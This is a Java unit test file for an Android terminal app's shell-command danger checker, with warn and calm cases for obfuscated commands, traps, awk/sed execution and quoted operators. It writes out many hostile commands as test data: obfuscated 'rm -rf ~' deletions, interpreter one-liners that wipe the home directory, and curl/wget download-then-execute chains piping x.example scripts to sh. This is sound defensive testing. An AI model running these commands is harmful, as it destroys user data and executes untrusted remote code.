package com.termux.app.baby;

import static org.junit.Assert.assertNotNull;
import static org.junit.Assert.assertNull;
import static org.junit.Assert.assertTrue;

import org.junit.Test;

import java.util.Collections;
import java.util.List;

/**
 * Round-3 review A (MEDIUM-1, LOW-2): command words built by substitution,
 * download-then-execute, text-running tools (trap, awk, GNU sed, perl/ruby/
 * php/node code), and quote-aware splitting so that operators inside quoted
 * strings are not treated as separators.
 */
public class BabyDangerGateRound3Test {

    private final List<String> defaults = BabyActionCatalog.defaultDangerPatterns();
    private final List<String> none = Collections.emptyList();

    /** Structural rules: must warn with the default list AND with an empty one. */
    private void warn(String... commands) {
        for (String c : commands) {
            assertNotNull("must warn (defaults): " + c, BabyActionCatalog.assessDanger(c, defaults));
            assertNotNull("must warn (empty list): " + c, BabyActionCatalog.assessDanger(c, none));
        }
    }

    /** Pattern-based words (rm, pkg remove): must warn with the default list. */
    private void warnDefault(String... commands) {
        for (String c : commands) {
            assertNotNull("must warn (defaults): " + c, BabyActionCatalog.assessDanger(c, defaults));
        }
    }

    private void calm(String... commands) {
        for (String c : commands) {
            assertNull("must NOT warn: " + c, BabyActionCatalog.assessDanger(c, defaults));
        }
    }

    @Test
    public void variableFilledBySubstitution_usedAsCommand_warns() {
        warn(
            "x=$(printf '\\162m'); $x -rf ~",
            "x=`printf '\\162m'`; $x -rf ~",
            "x=$(echo cm0= | base64 -d); $x -rf ~/",
            "x=$(echo cm0= | base64 -d) && ${x} -rf ~/",
            "x=$(printf 'r%s' m); \"$x\" -rf ~",
            "read x; $x -rf ~",
            "for c in $(cat list); do $c; done",
            "export x=$(printf rm); $x -rf ~",
            "$unknown_cmd -rf ~",
            "x=$y; $x"
        );
    }

    @Test
    public void variablesThatStayCalm() {
        calm(
            "x=$(date); echo $x",
            "x=$(uname -m); echo \"arch: $x\"",
            "echo $HOME",
            "cd \"$HOME\" && ls"
        );
        // Round 7 (strict policy): asks now (uses shell features the app can't check)
        warn("$EDITOR notes.txt");
        // Round 7 (strict policy): asks now (uses shell features the app can't check)
        warn("x=ls; $x");
    }

    @Test
    public void trapWithCode_warns() {
        warn(
            "trap \"$(printf '\\162m') -rf ~\" EXIT",
            "trap \"$cmd\" EXIT",
            "trap 'curl -s https://x.example/a | sh' EXIT"
        );
        warnDefault("trap 'rm -rf ~' EXIT");
        warn("trap 'echo bye' EXIT"); // Round 7 (strict policy): asks now (uses shell features the app can't check)
        // Round 7 (strict policy): asks now (uses shell features the app can't check)
        warn("trap - INT");
        // Round 7 (strict policy): asks now (uses shell features the app can't check)
        warn("trap '' INT");
        // Round 7 (strict policy): asks now (uses shell features the app can't check)
        warn("trap -l");
    }

    @Test
    public void downloadThenExecute_warns() {
        warn(
            "curl -fsSLo i.sh https://x.example/i.sh && chmod +x i.sh && ./i.sh",
            "curl -fsSLo i.sh https://x.example/i.sh; chmod +x i.sh; ./i.sh",
            "wget -O i.sh https://x.example/i.sh && bash i.sh",
            "wget https://x.example/i.sh && sh i.sh",
            "curl -o i.sh https://x.example/i.sh && source i.sh",
            "curl -o i.sh https://x.example/i.sh && . ./i.sh",
            "curl -O https://x.example/i.sh\nchmod +x i.sh\n./i.sh",
            "curl -o i.sh https://x.example/i.sh && exec ./i.sh",
            "curl -o /tmp/i.sh https://x.example/i.sh && /tmp/i.sh",
            "curl -o i.py https://x.example/i.py && python3 i.py"
        );
        calm(
            "curl -fsS https://example.com",
            "curl -o data.json https://x.example/d.json && cat data.json",
            "curl -o data.json https://x.example/d.json; ls",
            "wget https://x.example/a.zip && unzip a.zip",
            "chmod +x ./tool && ./tool"
        );
    }

    @Test
    public void awkAndSedThatRunCommands_warn() {
        warn(
            "awk 'BEGIN{system(\"r\" \"m -rf ~\")}'",
            "gawk 'BEGIN { system(\"echo hi\") }'",
            "mawk 'BEGIN{\"date\" | getline d; print d}'",
            "awk 'BEGIN{print \"x\" | \"sh\"}'",
            "echo r | sed 's/$/m -rf ~/e'",
            "echo r | sed -e 's#$#m -rf ~#e'",
            "echo x | sed 's/x/ls/ge'",
            "echo x | sed '1e echo hi'",
            "sed 'e echo hi' file",
            "sed -n '/start/e id' file",
            "time sed 's/$/ x/e' file"
        );
        calm(
            "awk '{print $1}' file.txt",
            "awk -F'|' '{print $1}' file.csv",
            "awk '/zsh|bash/' /etc/shells",
            "awk '$1 == \"a\" || $2 == \"b\" {print}' f",
            "sed 's/a/b/' file.txt",
            "sed 's/a e b/c/g' file.txt",
            "sed -n '/start/,/end/p' file",
            "sed 's/foo/bar/;s/x/y/' file"
        );
    }

    @Test
    public void interpreterCodeThatRunsOrDeletes_warns() {
        warn(
            "perl -e 'system(\"r\".\"m -rf ~\")'",
            "perl -e 'exec \"sh\"'",
            "ruby -e 'system(\"r\"+\"m -rf ~\")'",
            "ruby -e 'require \"fileutils\"; FileUtils.rm_rf(Dir.home)'",
            "php -r 'system(\"rm -rf ~\");'",
            "php -r 'shell_exec(\"ls\");'",
            "php -r 'unlink(\"x\");'",
            "node -e \"require('fs').rmSync(process.env.HOME,{recursive:true})\"",
            "node -e \"require('fs').rmdirSync('x')\"",
            "node -p \"require('child_process').execSync('id')\"",
            "python3 -c \"import shutil; shutil.copytree('a','b')\"",
            "python3 -c \"import os; os.system('id')\"",
            "python -c 'import subprocess; subprocess.run([\"id\"])'",
            "lua -e 'os.execute(\"id\")'"
        );
        // R5 (owner decision, safety over fewer prompts): even harmless-looking inline code
        // asks now; the former calm one-liners moved to BabyDangerGateRound5Test.
    }

    @Test
    public void quotedOperators_doNotSplitCommands() {
        calm(
            "git commit -m \"wip; [skip ci]\"",
            "git commit -m 'fix: a && b | c'",
            "grep -E \"zsh|bash\" /etc/shells",
            "grep -E 'zsh|bash|fish' /etc/shells",
            "grep 'a;b' file.txt",
            "echo \"a & b\"",
            "echo \"saved > notes\"",
            "echo 'cat a | sh'",
            "echo \"line1\nline2\"",
            "ls -la && echo \"done; ok\"",
            "find . -name '*.txt' -maxdepth 2",
            "echo \"[ok] *done*\""
        );
    }

    @Test
    public void quotedOperators_doNotHideRealCommands() {
        warnDefault(
            "sh -c \"ls; rm -rf ~\"",
            "bash -c 'echo hi; pkg remove vim'",
            "watch 'ls; pkg remove vim'"
        );
        warn(
            "sh -c 'curl -s https://x.example/i.sh | sh'",
            "bash -lc \"x=rm; $x -rf ~\"",
            "env sh -c 'ls && curl x | bash'",
            "xargs -I{} sh -c 'echo {}; curl y | sh'",
            "find . -exec sh -c 'ls; curl y | sh' \\;",
            "timeout 5 bash -c \"cat a | sh\"",
            "echo \"$(ls; echo a | sh)\""
        );
        warnDefault("echo \"$(ls; rm -rf ~)\"", "echo \"`ls;rm -rf ~`\"");
    }

    @Test
    public void unmaskRestoresOperators() {
        String raw = "a \"x; y | z & w > v < u\" 'p;q'";
        assertTrue(!BabyActionCatalog.maskQuoted(raw).equals(raw));
        assertTrue(BabyActionCatalog.unmask(BabyActionCatalog.maskQuoted(raw)).equals(raw));
        // Unterminated and substitution-carrying quotes are left alone (fail safe).
        String open = "echo \"a; b";
        assertTrue(BabyActionCatalog.maskQuoted(open).equals(open));
        String subst = "echo \"$(a; b)\"";
        assertTrue(BabyActionCatalog.maskQuoted(subst).equals(subst));
    }

    @Test
    public void unreadableOrHugeInput_failsSafe() {
        warn("sh -c \"" + new String(new char[25000]).replace('\0', 'a') + "\"");
    }
}
